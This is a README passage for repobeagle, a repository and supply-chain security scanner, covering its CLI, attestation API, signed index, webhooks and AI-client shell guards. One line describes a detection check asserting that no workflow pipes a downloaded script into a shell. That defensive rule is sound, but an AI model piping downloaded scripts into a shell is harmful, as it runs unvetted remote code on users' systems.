repobeagle index --skills [ENTRY...] [--out DIR] [--jobs N] [--cap N] [--sign [--key FILE]] [--rebuild] [--repos FILE] [--no-docker] [--no-osv] [--no-trust] [--timeout S] [--json FILE] [--no-color]
repobeagle index --weights-feed --feed-key FILE [--out DIR] [--feed-days N] [--feed-sequence N] [--json FILE]
repobeagle inventory --db FILE observations [--kind weight|skill|package] [--change-state new|unchanged|changed|missing] [--outcome ALLOW|REVIEW|BLOCK|INSUFFICIENT] [--redacted] [--json FILE]
repobeagle inventory --db FILE approve KIND LOCATOR [--digest DIGEST] [--json FILE]
repobeagle ignore [RULE [--reason TEXT] [--until YYYY-MM-DD]] [--file FILE] [--list] [--report r.json] [--json out.json]
repobeagle policy [DIR] [--sign | --verify] [--key FILE] [--identity-regexp RE] [--json out.json]
repobeagle init [dir] [--profile strict|balanced|relaxed] [--badge-branch BRANCH] [--repo OWNER/NAME] [--tools-ref REF] [--dry-run] [--force]
repobeagle export <report.json> [--format sarif|markdown|html|json] [-o out]
repobeagle card <report.json> [-o card.png] [--rec LINE --rec LINE] [--html-only FILE]
repobeagle compliance <report.json> [--framework gdpr|ccpa|soc2] [--mapping FILE] [--json out.json]
repobeagle feedback <report.json> (--false-positive|--miss) [--rule RULE] [--file FILE[:LINE]] [--attach] [--no-open] [--repo OWNER/NAME]
repobeagle scan <archive.zip|archive.tar.gz> [scan flags]
repobeagle rules lint|test <pack-file-or-dir>...
repobeagle run [--dry-run|--yes|--force] [--repo TARGET] [scan flags] -- <npx|pnpm dlx|yarn dlx|bunx|pipx run|uvx|cargo install|hf download|modelscope download|openface pull ... | npx skills add|use|install ...>
repobeagle hook install [--uninstall] [--hook-file PATH] [--min-severity high] [--no-docker] [--fast] [--max-seconds 300] [--with-network]
repobeagle hook check [--tree DIR] [--min-severity high] [--no-docker] [--fast] [--with-network]
repobeagle map <git-url | local-dir | --report r.json> [--strict|--relaxed] [--network]
repobeagle web <http(s):// | file://> [--assets N] [--json out.json]
repobeagle mcp [--verdict-cache DIR --verdict-key FILE]
repobeagle scan-worker [--max-requests N]
repobeagle on [--dry-run] [--no-shell] [--no-hooks] [--client CLIENT ...] [--strict] [--json]
repobeagle off [--json]
repobeagle protect [--out NEW_DIR | --hook CLIENT|generic | (--wizard|--install|--status|--rollback) --profile DIR [--client CLIENT ...] [--json]]
repobeagle db [--update] [dir]
repobeagle --version | version
repobeagle --list-personas
repobeagle doctor [--json]
repobeagle update [--check]
```

`repobeagle protect` discovers client executables on PATH, exports templates (`--out NEW_DIR`) or installs/status/rolls back native pre-execution guards in an explicit profile (`--profile DIR`). Clients are Claude Code, Codex, Cursor, OpenClaw, OMP (oh-my-pi), OpenCode, Pi and Gemini CLI. Generated OMP/OpenCode/Pi JavaScript adapters and the Gemini `BeforeTool` hook fail closed on malformed input, spawn errors, non-zero exits, timeouts and invalid output; they guard only recognized shell tool names and are not isolation. `--hook CLIENT` reads one JSON event on stdin in the client's native shape; `--hook generic` returns `{"decision":"allow"}` or `{"decision":"deny","reason":"..."}` for other clients. See [protection](docs/protection.md) for paths, upstream interfaces, generic integration and limits.

### Target shorthand and plain-English output

Targets may use explicit forms or the same shorthand everywhere the command
accepts a target. Explicit forms remain unchanged.

| Shorthand | Explicit equivalent | Commands |
| --- | --- | --- |
| `owner/repo`, `github:owner/repo`, `github.com/owner/repo` | `https://github.com/owner/repo.git` | `scan`, `privacy`, `map`, `run --repo`, `batch` |
| `https://skills.sh/<owner>/<repo>[/<skill>]`, `skills.sh/<owner>/<repo>[/<skill>]` | `https://github.com/owner/repo.git` | `scan`, `privacy`, `map`, `run --repo`, `batch` |
| `https://skills.sh/site/<host>/<skill>` | `https://<host>/.well-known/agent-skills/<skill>` | `scan`, `privacy`, `map`, `run --repo`, `batch` |
| `https://skills.sh/<owner>/<repo>[/<skill>]` | `owner/repo` | `head`, `gate`, `verify`, `trend` |
| `hf:owner/model`, `hf:datasets/owner/model` | `https://huggingface.co/owner/model` (scan) or `hf://owner/model` (get) | `scan`, `privacy`, `map`, `get` |
| `npm:pkg@1.0.0` | `npm://pkg@1.0.0` | `get` |
| `pypi:pkg==1.0.0` | `pypi://pkg==1.0.0` | `get` |
| `docker:registry/repo:tag`, `oci:registry/repo:tag` | `oci://registry/repo:tag` (`docker:alpine:3.19` maps to `oci://docker.io/library/alpine:3.19`) | `get` |
| `github:owner/repo`, `owner/repo`, GitHub URLs | `owner/repo` | `head`, `gate`, `verify`, `trend` |

An existing local path stays local. A bare `owner/repo` that also exists as a
local path is rejected as ambiguous: use `./owner/repo` for the local path or
`github:owner/repo` for GitHub. `get` rejects ambiguous bare package or
repository names and asks for an explicit prefix; `scan` rejects artifact
prefixes and points at `get`. Option-shaped targets (`-foo`), control characters
and traversal segments are rejected before any network or filesystem work. Only
Hugging Face model URLs (`hf:owner/model` or `https://huggingface.co/owner/model`)
are index-first eligible; datasets, spaces, studios, extra paths and lookalike
hosts still scan live but never query the public index.

skills.sh pages resolve to the source they install from: a GitHub repository for
`/<owner>/<repo>[/<skill>]`, or the RFC 8615 well-known endpoint for
`/site/<host>/<skill>` (`head` learns only the GitHub form). The well-known
fetcher tries the `agent-skills` and `skills` indexes (refusing conflicting ones),
supports v0.1 file lists and v0.2 `skill-md`/`archive` artifacts with `sha256:`
digest verification, uses the bounded `Transport` with the active policy's
allowed hosts, and fails closed on missing files, unsafe paths, oversize files
(above the 1,500,000-byte scanner limit), symlinks, excluded directories,
truncated/encrypted archives, nested extraction over the shared 25 MiB budget,
or a tree without `SKILL.md`. Only bare domains, root URLs and explicit
`/.well-known/` URLs are accepted; direct or ambiguous download URLs are refused.
`meta.target` is the resolved source (so policy host checks see the real host),
and the fetch details are recorded under `meta.skills_source`. A
`/<owner>/<repo>/<skill>` selector is preserved: findings are tagged
`selected`, `sibling` or `shared` and summarized under `meta.skill_scope` while
the verdict stays repo-wide; `--skill-selector NAME_OR_PATH` (repeatable) applies
the same attribution to local or CLI sources, and unresolved/ambiguous selectors
are reported as notes instead of narrowing the verdict. skills.sh packs
(`/p/...`), direct download URLs, `skills install` without a source and
`update`/`upgrade`/`sync` are refused rather than scanned partially.

The default scan console view is compact and responsive: header, target,
provenance, action verdict (or risk headline), concise finding-specific why,
`WHAT HAPPENS` evidence tree, `RISK` categories, `RECOMMENDATION`, coverage
(including gaps) and elapsed time. Tree paths are built only from recorded graph
evidence and label `[declared]`/`[inferred]` and target objects such as
`credentials (.ssh/)`; nothing is executed to produce them. Safety notices stay
visible in the compact view: FAST tier, changed-only scope, AI demotion, action
judge status (`JUDGE_BLOCK` when present), unavailable/failed scanners and
partial coverage/incomplete scans. Explicit `--all`, `--group-by` and
`--min-severity` requests still show the filtered findings without requiring
`--verbose`. `--verbose` restores the full technical report: plain `Summary`,
`Decisive evidence`, `Confidence`, `What to do`, ledger, all action decisions,
detailed findings and provenance verification fields. `--json` report keys and
exit codes remain compatible.

`repobeagle explain` takes a report produced by `scan --json` and prints the threshold arithmetic behind its verdict — which profile threshold was met, the margin to the next tier, and the largest rule contributors. It never re-scans and touches no network, so it works on a report someone shared with you. The output also reports confidence, coverage (`complete`, `scope`, missing checks, suppressed count), the consumer decision with decisive evidence ids and next step, and the top findings with their remediation. `--json FILE` writes the same structured explanation (`schema: repobeagle-explanation`: verdict stored/recomputed/consistent, counts, thresholds, next step, decision, confidence, coverage, contributors, top findings, planner) for rules or reports.

It also plans the decision: `--accept <rule>…` (rule ids or globs, the same matching as `.repobeagleignore`) simulates accepting them and prints the verdict after, plus the counts that remain — accepting rules must not hide the fact that findings remain, so the remaining counts are always printed. `--target green|yellow` chooses whole rules itself, each step the rule that moves the verdict closest to the target (lighter rules win ties), and stops when the target is reached. `--write` appends the accepted/planned rule ids to `.repobeagleignore` (or `--ignore-file FILE`) with a reason comment (default: `reviewed with repobeagle explain --write`), skipping ids that are already there, so the next scan suppresses them. If the AI review sets the verdict independently of the findings, the planner says the target cannot be reached that way. Example:

```console
$ repobeagle explain report.json --target yellow
planner:
  planned (each step the rule that moves the verdict closest to the target): Vulnerable dependency (3 finding(s))
  after the plan: YELLOW  (remaining findings: critical 0, high 2, medium 4)
  target yellow: reached
```

`repobeagle explain <rule>` teaches a rule id: severity range, meaning, the mechanical remediation when one exists, and up to three positive examples recorded by the R7 corpus as `repo@sha:file:line` with a GitHub link pinned to that line (`#L<line>`). Every documented rule id resolves from the R4 registry (sentence-style checks resolve too, without a documented severity); an unknown id exits 2 with close matches. Examples come from `tests/corpus-baseline.json`, so no scan or network is needed. `explain <report.json>` keeps its report mode.

`repobeagle diff` compares two reports and classifies what the change added or removed, matching on rule id + file so line moves and re-indentation are not counts as changes. It exits 1 when an added finding is at or above `--min-severity` (default `medium`), which is the gate to use in CI: keep yesterday's report, scan the PR, and fail only on *new* findings. Like `explain`, it never re-scans. `scan --baseline old.json --baseline-min-severity high` does the scan and the same gate in one command: it exits 1 only when the scan added a finding at/above the threshold, and the verdict exit code is deliberately not used in that mode. `--baseline-min-severity` is separate from `--min-severity`, which only controls printing.
`repobeagle trend` reads the per-SHA reports that `scan.yml` already publishes (`report-<sha>.json` on the badge branch) and turns them into a verdict and rule history: ordered verdicts, first RED, per-rule regressions (a rule that appears after a report without it), the current streak, and the reason each malformed or incomparable report was skipped. A local directory of `report-*.json` or explicit report files needs no network; a GitHub slug lists the badge-branch commits (GitHub API, honors `BEAGLE_GITHUB_TOKEN`/`GITHUB_TOKEN`) and fetches the reports those commits name. Reports whose `meta.ruleset` or `version` differs from the newest report are skipped, because their rule ids are not comparable. `--json` emits the same ordered series for charts; no scan is re-run.

`repobeagle serve` exposes the attestation API over HTTP: `GET /v1/scan/<owner>/<repo>[/<ref>]` returns the report for a 7–40 character commit (omitted ref = HEAD), `/v1/scan/<owner>/<repo>/<ref>/bundle` returns the Sigstore bundle, `/o/<owner>/<repo>` renders the self-contained HTML report and `/healthz` is the unauthenticated liveness check. A scan runs once per resolved commit and the bytes are then immutable on disk under `--cache` (a corrupt cache entry is re-scanned, never served). Budgets are sliding windows: `--ip-budget` requests per hour per address and `--repo-budget` scans per hour per repository; over budget the answer is `429` with `Retry-After`, never a wrong verdict. `--sign` signs each report with cosign keyless signing under GitHub OIDC (the `service.yml` identity) or with `--key`; an unsigned report is labeled in `meta.service.signed`, `X-Repobeagle-Signed: false` and `/bundle` answers 404. The service uses the pinned image when Docker is available and scans in-process otherwise (`--no-docker` forces the latter). Budgets and locks are per process, so a restart resets them.

From the repository root, start the API on localhost. Docker prints the container ID. Run `docker stop <container-id>` before reusing port 8080.

```bash
docker run --rm -d -p 127.0.0.1:8080:8080 -v beagle-cache:/tmp --entrypoint python3 "ghcr.io/javierbits/repobeagle:$(cat VERSION)" \
  /opt/repobeagle/repobeagle.py serve --host 0.0.0.0 --port 8080
curl -fsS --retry 5 --retry-connrefused http://127.0.0.1:8080/v1/scan/javierbits/repobeagle | jq .verdict
```

Local repositories can be served too (`--root DIR` → `/v1/scan/local/<directory>`), which is what the offline tests exercise; GitHub mode resolves HEAD and missing refs with `git ls-remote` and scans the resolved commit. The acceptance workflow `.github/workflows/service.yml` starts the service with keyless signing, fetches a scan and its bundle, verifies them with `repobeagle verify`, repeats the request for byte-identical cached output, and proves the `429` path.

#### Watch subscriptions (verdict changes)

`POST /v1/watch` subscribes a repository to verdict-change events. `repo` is `owner/name` (or `local/<dir>`); `channel` is `webhook`, `slack` (both need a URL) or `json`/`rss` (pull-only). The response carries the unguessable `id`, a `secret` shown once, the receiver `url`, absolute `unsubscribe_url` and feed URLs:

```bash
curl -sX POST localhost:8080/v1/watch -H 'Content-Type: application/json' \
  -d '{"repo":"javierbits/repobeagle","channel":"webhook","url":"https://example.com/hook"}'
# => {"id":"...","secret":"...","unsubscribe_url":".../v1/watch/<id>/unsubscribe",
#     "feeds":{"json":".../v1/watch/<id>.json","rss":".../v1/watch/<id>.rss"}}

curl -s localhost:8080/v1/watch/<id>.json     # event history (bounded)
curl -s localhost:8080/v1/watch/<id>.rss      # RSS 2.0
curl -s localhost:8080/v1/watch/<id>/unsubscribe
```

The receiver `url` is returned only in the POST response: `GET /v1/watch` and `GET /v1/watch/<id>` omit it, so an unauthenticated listing cannot leak a webhook or Slack URL (a bearer credential).

The first successful scan of a repository only establishes a baseline. A later **new** commit/tree that changes the verdict (either direction) or adds a previously unseen rule id produces **one** event per subscription, containing `transition`, `new_rules`, up to 20 added findings with `file:line`, counts, the report URL and that subscription's unsubscribe link; re-serving the same SHA from the immutable cache sends nothing. A profile/ruleset/privacy-mode change re-baselines silently, so a scanner upgrade cannot notify every repository.

Push bodies are signed exactly like a webhook receiver expects: `X-Repobeagle-Signature: sha256=<hex>` is HMAC-SHA256 over the raw body with the subscription `secret`, plus `X-Repobeagle-Delivery` (dedupe id) and `X-Repobeagle-Event`. Slack receives a signed `{"text": ...}` posting. Redirects are followed only when the target still passes validation. `webhook`/`slack` URLs must be `http(s)` and resolve to public addresses by default (SSRF guard); pass `--watch-allow-private` for a self-hosted receiver on loopback/private space. `--watch-timeout` bounds each POST, delivery failures are recorded in `last_error` without failing the scan, and subscriptions persist in `<cache>/_watch/subscriptions.json` (mode `0600`, per-repo/per-service caps, at most 20 events per subscription).

`repobeagle app` runs the GitHub App webhook server. `pull_request` (`opened`, `synchronize`, `reopened`, `ready_for_review`) and default-branch `push` deliveries are signature-checked (`X-Hub-Signature-256`), queued (GitHub must get its 2xx in seconds) and scanned statically with the same `scan` flags as every other frontend. Pull requests are scanned with `--since <base>` so the comment says `changed files only`; the tree is fetched and never executed. Results are published as exactly one PR comment (edited in place on every push, found by a marker) and one check run per commit (`success`/`neutral`/`failure` for GREEN/YELLOW/RED, updated in place when the same delivery is replayed). A failed scan produces a failing check run and a comment that says so, instead of silence.

App permissions: `contents: read`, `metadata: read`, `pull_requests: write`, `issues: write`, `checks: write`. Configure `BEAGLE_APP_ID` + `BEAGLE_APP_PRIVATE_KEY` (PEM path or inline PEM; RS256 installation token) or a pre-issued `BEAGLE_INSTALLATION_TOKEN`, plus `BEAGLE_APP_WEBHOOK_SECRET`, and point the App's webhook URL at `https://<host>/webhook`. `--token` and `--root` make a single-installation or local test deployment possible without registering an App; the offline tests drive real signed webhook payloads against a stub GitHub API.

Export `BEAGLE_APP_WEBHOOK_SECRET`, replace the example app ID and make sure container UID 10001 can read the mounted key. Run from the repository root and forward webhook requests through your HTTPS proxy to the local port.

```bash
docker run --rm -p 127.0.0.1:8080:8080 \
  -e BEAGLE_APP_ID=123456 -e BEAGLE_APP_PRIVATE_KEY=/keys/app.pem -e BEAGLE_APP_WEBHOOK_SECRET \
  -v "$PWD/app.pem:/keys/app.pem:ro" --entrypoint python3 "ghcr.io/javierbits/repobeagle:$(cat VERSION)" \
  /opt/repobeagle/repobeagle.py app --host 0.0.0.0 --port 8080
```

The image's entrypoint is the in-container scanner (`repobeagle.py _inner`), so `serve` and `app` need `--entrypoint python3` and the script path, as above. The image runs as uid 10001; the cache volume is mounted at `/tmp` because a new named volume takes the permissions of the directory it is mounted over, and `/tmp/.cache` does not exist in the image (a volume there is root-owned and `serve` exits with `Permission denied`).

The [public index](https://repobeagle.javierbits.com/) is a historical view.
Compare the displayed revision with the exact bytes you intend to use. The weekly
refresh is scheduled for Mondays at 05:43 UTC and can lag upstream by a week or
longer. Maintainers can dispatch `index.yml` on `main` for an earlier refresh.
Ordinary pushes do not publish. Relevant pull requests run `python3 tests/test_index.py`
and `python3 tests/test_index_first.py` against local fixtures with temporary
signing keys and read-only permissions. The planned continuous publisher should
replace the weekly schedule only after verification and rollback checks. Keep one
publisher active.

### Index-first lookup and provenance

Report-only `scan` of a public GitHub repository or a public non-gated Hugging Face
model repository can reuse the official signed index before cloning. The order is
strict:

1. Resolve the target and confirm **public** visibility directly at the provider
   without credentials (no tokens, cookies or redirects). GitHub uses the
   unauthenticated repository and commit APIs. Hugging Face models use the
   anonymous `/api/models/<owner>/<name>` API even when `HF_TOKEN` is set, require
   a canonical `id`/`modelId` matching the requested slug, `private: false`,
   `gated: false` and not disabled, and resolve pinned full SHAs through the
   anonymous revision endpoint. Local paths, private/gated/disabled repositories,
   Hugging Face datasets/spaces/studios, extra path segments, credential-bearing
   URLs, plain HTTP, lookalike hosts, non-eligible targets, branch/tag refs and
   consumer/maintainer/policy/analysis-affecting contexts never query the index.
2. Resolve one full commit SHA; fallback scans stay pinned to that SHA.
3. Prefer a compatible local verified cache under
   `$XDG_CACHE_HOME/repobeagle/index/v1/<provider>/` (`github` or `huggingface`,
   segregated by provider); every cache hit re-verifies the exact bytes copied from
   the cache with cosign and rebuilds provenance rather than trusting cached
   metadata.
4. Otherwise fetch the direct per-SHA
   `results/<owner>/<repo>@<sha>.json` and `.sigstore.json` files (never a catalog,
   redirect or token), verify them with the official index workflow identity and
   `token.actions.githubusercontent.com`, then check compatibility: scanner
   version, exact provider identity/mode (`meta.index.mode` must be `github` or
   `huggingface` and match the target), full SHA/repository/target binding,
   ruleset and ruleset version, profile, privacy mode, redaction, full scope,
   complete report, exact `scan_options` (no consumer/local-only options),
   matching scanner image digest for Docker scans, verified OSV evidence when
   enabled, verified GitHub trust evidence when enabled (the trust stage is
   GitHub-only, so Hugging Face reports carry no trust entry), and freshness
   (`BEAGLE_INDEX_MAX_AGE_SECONDS`, default 7 days).
5. Missing, stale, unverified, incompatible or timed-out lookups fall back to the
   normal live scan. Index reuse never authorizes an action: consumer decisions
   still require live analysis and local policy.

`--fresh` skips the analysis cache and public/local index; `--no-index` (or
`BEAGLE_NO_INDEX=1`, which older workflow binaries safely ignore) skips the index
cache and public lookup; `BEAGLE_OFFLINE=1` also opts out of the index. For a
network-limited scan use the existing `--no-osv --no-trust` flags (remote git
fetch still requires the network). `--verbose` prints the verification details. The producer
records `meta.scan_options`, `meta.index.mode` (`github`/`huggingface`),
`scanned_repo`/`scanned_sha` and `image_ref`/`image_digest` evidence, resolves
Hugging Face entries to an immutable SHA and pins the scan to it, and signs every
published report with the same official workflow identity (`index.yml` scans
`tools/index-repos.txt`, `tools/index-huggingface.txt` and
`tools/index-modelscope.txt` with `--sign` and verifies all reports before
deploying). The workflow runs scans in the signed release image pinned by digest
and verifies the host OSV scanner download against `checksums.txt`. Old reports
without the required evidence are refreshed on the next index build. Stale GitHub
and Hugging Face reports refresh by age, including when the pinned image digest
changes; ModelScope entries stay static and are only rescanned when their
revision or compatibility inputs change. Existing signed files are never replaced
unless a new report is signed successfully.

Every report carries `meta.provenance` (`source`: `index`, `local-cache` or
`live`; `verified`, `verification`, `signer_identity`, `issuer`, `index_url`,
`bundle_url`, `report_sha256`, `bundle_sha256`, `verified_at`, `fetched_at`,
`scanned_at`, `age_seconds`, `revision`, `revision_kind`, `lookup_seconds`,
`scan_seconds`, `elapsed_seconds`, `cache`, `fresh`, `max_age_seconds`,
`index_attempt`). The console prints the compact provenance line; `--verbose`
prints the details. Example `meta.provenance` from a live scan:

```json
{
  "source": "live",
  "verified": false,
  "verification": "live-scan",
  "revision": "sha256:294acc665c67…",
  "scanned_at": "2026-12-19T23:32:15Z",
  "age_seconds": 0.0,
  "lookup_seconds": 0.0,
  "scan_seconds": 0.1,
  "elapsed_seconds": 0.03,
  "cache": "disabled",
  "index_attempt": {"eligible": false, "reason": "local targets are never sent to the public index"}
}
```

`repobeagle index` resolves curated GitHub and model repository entries. It reuses
eligible signed results when revision, scanner, ruleset, profile, scan options,
image identity and freshness still match. GitHub and Hugging Face entries refresh
when their signed report is older than `BEAGLE_INDEX_MAX_AGE_SECONDS` or when the
pinned image digest changes; ModelScope entries stay static and keep reuse for an
unchanged revision to avoid unnecessary rescans. Existing signed files are
preserved unless a new scan signs successfully.
Each repository has a latest page and a history of per-revision pages linked to
raw reports. The filter also accepts commit IDs, rules, capabilities and network
destinations. Coverage describes source inspection. Changes in rules or tools can
affect the history even when behavior is unchanged.

To regenerate an existing trusted output directory locally, run
`repobeagle index --out public --rebuild`. This replaces derived pages, catalog.json
and llms.txt without scanning, verifying or signing anything. Review catalog.json
for paths and revisions. The bundle field indicates presence only. Published
consumers must still verify the report and its identity independently.

`--sign` signs each report with cosign (keyless under GitHub OIDC, or `--key`); a report is only published with its `.sigstore.json` bundle, and the workflow runs `repobeagle verify` on every published report before deploying. `verify`'s default identity accepts the `index.yml` workflow. Local directories are accepted as entries (`local/<dir>`), which is what the offline tests use; `--out public` is the artifact root and is ignored by git.

`tools/scoreboard.py` is the precision/detection scoreboard (R7): `tests/corpus.yml` pins an honest cohort of twelve popular repositories by commit and the labeled trap fixtures as the detection cohort. The honest cohort measures false-positive drift — per-rule hit totals and the median finding count are the budget in `tests/corpus-baseline.json` — while the detection cohort asserts that every expected rule and verdict label still fires. Detection entries can also assert a finding's exact location with `expect` mapping entries or a `locations` list (`rule`, `file`, optional `line`), and `forbid` entries fail when a look-alike fixture fires a rule it must not. Scans run in the pinned image with OSV/trust disabled so results are comparable; `--update-baseline` is a reviewed decision and the diff names every rule that moved. `.github/workflows/corpus.yml` runs it nightly, publishes the Markdown/JSON scoreboard as a job summary and artifact, and fails the job on any regression. The offline tests cover the median/rule gate and both detection failure modes with local fixtures.

`repobeagle release <owner/repo>` answers the question a repo scan cannot: *was the published package built from this repository?* It resolves the release tag (or `--tag`), fetches the registry metadata and artifact (npm/PyPI/crates, auto-detected from the manifest, or `--registry-json`/`--tarball` for offline runs) and compares semantics, never bytes: install hooks (`preinstall`/`install`/`postinstall`), dependency sets and ranges, package name/version, and a coarse file inventory (generated/minified files legitimately differ). Findings name exactly what moved: `release-drift` high for an added hook, an added dependency, a name/version mismatch, or a registry/artifact version mismatch; medium for a dropped hook or a changed range; info for repo dependencies absent from the artifact. Provenance is reported explicitly: `release-provenance` info when the registry carries npm `dist.attestations` or PyPI signatures, `no-provenance` low when it does not. The command exits 1 on a high drift, 0 when consistent, and 2 when the comparison cannot be made. It never executes package code. `--repo`, `--tarball` and `--registry-json` make it fully offline, which is how the fixtures are tested.

`meta.checks` (and the `Checks run:` line) is the rule-level evidence ledger: for the top ten high-signal rules it records whether the check family evaluated the repository, how many text files it examined, the hits and suppressed count, and the negative assertion that a zero-hit result proves (for example "no workflow pipes a downloaded script into a shell"). Only counters are stored, never per-file lists, so the JSON growth is constant on a large repo; an incomplete scan marks the assertions unproven (`evaluated: false`). The rule list and assertions live in `repobeagle/evidence.py`, and documented rules take their metadata from the R4 registry.

`repobeagle diff <git-url>@<refA> <git-url>@<refB>` is the version review: it scans both refs (pinned image or `--no-docker`) and reports only what changed. Findings are matched on rule + path, so line shifts are not additions; a finding that moved to a new path is reported as `moved` instead of an add/remove pair. The capability map is diffed too (new/removed network hosts, secret paths, subprocesses, environment variables, storage), and the JSON keeps both sides' ref, commit, verdict, counts and ruleset. It exits 1 when an addition is at/above `--min-severity` (default medium), 0 when nothing gated changed, and 2 when a scan cannot be made. Both refs and stored-report modes also emit a `security` summary: verdict regression/improvement, severity-count deltas, new/removed capabilities, and dependency-path additions/removals (with `available: false` when the reports carry no dependency evidence). `meaningful` is true for a verdict regression, new critical/high findings, new capabilities or new dependencies.

`repobeagle qualify REPORT [--json out.json]` qualifies a stored `inspect`, `run`, `get` or `scan` report without re-scanning or executing anything. It exits 0 when every component is qualified, 1 when unqualified (with reasons) and 2 when the report is unreadable or malformed. Observation qualification requires a stronger isolation runtime (gVisor `runsc` or Kata VM), a worker image pinned by a full sha256 digest (an embedded `@sha256:` pin and `image_digest` must agree; conflicts/malformed pins fail), explicit `network: none` egress evidence (a missing field never defaults to denied), confirmed runtime start, instrumentation readiness, target execution, complete observation and independently verified cleanup; a weaker fallback is reported truthfully in `fallback`/`isolation_fallback` and is never accepted, and a quiet run without confirmed execution is `not_executed`, never qualified. Dependency-environment qualification requires a non-empty resolution with a platform, no unresolved requirements, no conflicts and no stale marker. Scan-report qualification requires a complete scan, non-partial scope and no insufficient decision or missing checks; dependency manifests without a resolved graph are noted, not silently qualified. `inspect --isolated` JSON now also carries `behavior` (executed, observed capability counts, blocked network attempts, confidence, truthful `isolation_fallback`) and `qualification`; isolated `run --json` results carry `isolation` and `qualification` as well.

`repobeagle supply-chain <report.json> [--json out.json]` summarizes supply-chain intelligence from a stored scan report without re-scanning: risk band, findings by category (`source_integrity`, `workflow`, `dependencies`, `provenance`, `vulnerability`) and severity, top findings with remediation, deduplicated recommendations, external provenance/attestation sources with staleness, OSV vulnerability evidence and offline-database state, dependency manifests (noting when the resolved graph is absent), coverage and the consumer decision. Invalid or unreadable input exits 2.

`repobeagle navigate [--list] [--once] [--json out.json]` is safe interactive terminal navigation: it lists command families (or reads a piped selection), prints the selected command's `--help`, and loops until `q`. It never executes the selected command or edits files; `--once` prints one help page and exits, and `--list`/`--json` are non-interactive.

`repobeagle fix <local-dir>` rewrites only the findings whose fix is mechanical: an unpinned `uses:` becomes a resolved 40-character commit SHA, and a top-level `permissions: write-all` becomes `contents: read`. It edits the flagged line in place (no YAML re-serialisation, so comments and layout survive), prints a unified diff, and `--dry-run` writes nothing. It never clones (check out the repo first) and never executes repository code. `--patch FILE` writes the unified diff as a reviewable patch (with `--dry-run` the checkout stays untouched); JSON output lists `suggested` non-mechanical remediation advice for the remaining findings, which is never auto-applied.

- Pins are resolved through the GitHub API. `--pins FILE` is a JSON `{owner/repo@ref: sha}` map for airgapped runs and tests; `--no-network` uses only that map, and an action it cannot resolve is skipped with a reason rather than guessed.
- Scope-level `permissions: <scope>: write` is deliberately left alone — whether a job needs write access is judgement. `write-all` is the broadest setting, so downgrading that is mechanical and reviewable; a job that needs more can add its own `permissions:` block.
- Review the printed diff before committing. Opening the PR is the workflow/App's job, not automated by `fix` yet.

Acceptance on `tests/fixtures/trap-gha` (copy, pins or network): both workflow files are rewritten, the re-scan loses `gha-unpinned-action`/`gha-write-permissions` and keeps the judgement findings, and `--dry-run` leaves the tree byte-identical (`tests/test_fix.py` asserts all three).

`repobeagle head <owner/repo | github-url | local-dir>` is the fast triage path: it fetches only a fixed metadata list through the GitHub contents API (or reads the same list from a local directory) — root manifests, README/PRIVACY/SECURITY/LICENSE, `SKILL.md`, `mcp.json`, `CODEOWNERS`, the PR template and every `.github/workflows/*.yml` — writes those files into a temporary tree and runs the offline agent checks. No clone, no Docker, no scanners, no repository code executed. The report says exactly what it is: `meta.scope = {scope: "metadata", paths_fetched, paths_available, paths, truncated}` and `meta.mode = "metadata (no clone, no scanners, …)"`.

- Rate limits: unauthenticated GitHub API is 60 requests/hour, so set `GITHUB_TOKEN`/`GH_TOKEN` (5,000/hour) for regular use. A 403 becomes a note and the verdict is computed from what arrived (`truncated: true`); if nothing was fetched the command exits 1 with the reason instead of inventing a verdict.
- Cache: per-slug responses live under `$XDG_CACHE_HOME/repobeagle/head` with a TTL (`BEAGLE_HEAD_CACHE_TTL`, default 3600 s); `--no-cache` bypasses it, and a cache hit is stated in the notes.
- `--markdown` prints the compact card for Slack/Discord/PR comments, and `--json` contains the same fields as a scan report, so a chat bot or unfurl service can consume it directly.
- Limits: metadata only. Source files, secrets, dependency advisories and the language-aware coverage are not fetched — a GREEN `head` is a triage signal, not a full-repo verdict.

`repobeagle export` converts a stored report to SARIF 2.1.0 (GitHub code scanning, Azure DevOps, VS Code), a Markdown table for a PR comment, a self-contained HTML page (inline CSS, no external assets, markup-escaped; snippets stay redacted), or normalized JSON. The same HTML is available during a scan with `--html out.html` (and on `head`). Every finding carries a stable `partialFingerprints` value and, when suppressed, an explicit SARIF suppression, so accepted findings stay visible but dismissed. The scan workflow uploads it when `upload-sarif: true`.
`repobeagle feedback <report.json> --false-positive|--miss` turns one finding into a prefilled GitHub issue in `javierbits/repobeagle` (`--repo OWNER/NAME` to change it): the URL contains the tool version, profile, ruleset, target and commit of the scan, the rule id, `file:line`, severity and the finding's title and snippet. The body is **always re-redacted** with `redact_pii` before the URL is built, so a report scanned with `--no-redact` cannot leak an email, phone, card or SSN through the issue; the body states whether the scan itself redacted. `--rule` selects the rule and `--file` disambiguates several findings (the command lists the candidates instead of guessing); the full report is attached only with `--attach`, and if the URL would exceed GitHub's limit the report is dropped first, then the snippet is truncated with a visible note. It prints the URL and opens it in a browser unless `--no-open` (use that in scripts). It only reads the stored report: no scan, no network.

`repobeagle scan --sbom sbom.json` writes a **CycloneDX 1.6** SBOM for the scanned tree, for enterprises that need an inventory next to the vulnerability report. Components come from the lockfiles already in the tree — `package-lock.json` (v1/v2/v3), `requirements.txt` (pinned `name==version`), `Cargo.lock` — as purls (`pkg:npm/lodash@4.17.21`, `pkg:pypi/flask@2.0.0`, `pkg:cargo/time@0.1.45`), with the manifest path on each component and the project itself as `metadata.component` rather than a library (capped at 5,000 components). OSV findings become `vulnerabilities` entries whose `affects[].ref` is the component purl and whose `ratings`/`recommendation` carry the advisory severity and fix; findings for packages absent from the lockfiles are skipped. The verdict, profile, ruleset, commit and severity counts are `metadata.properties` (`repobeagle:verdict`, …), and the document is deterministic (sorted components, serial derived from target+commit, no wall-clock timestamp). Limits: only those three manifest formats are read, unpinned/ranged requirements are not listed, and malformed manifests are named in `repobeagle:unparsed-manifests` instead of failing the scan. CI validates the npm/pip/cargo fixtures against the vendored official 1.6 schema (`tests/schema/bom-1.6.schema.json`, `tests/test_sbom.py`), pinned to 1.6 so schema drift cannot change the output silently.
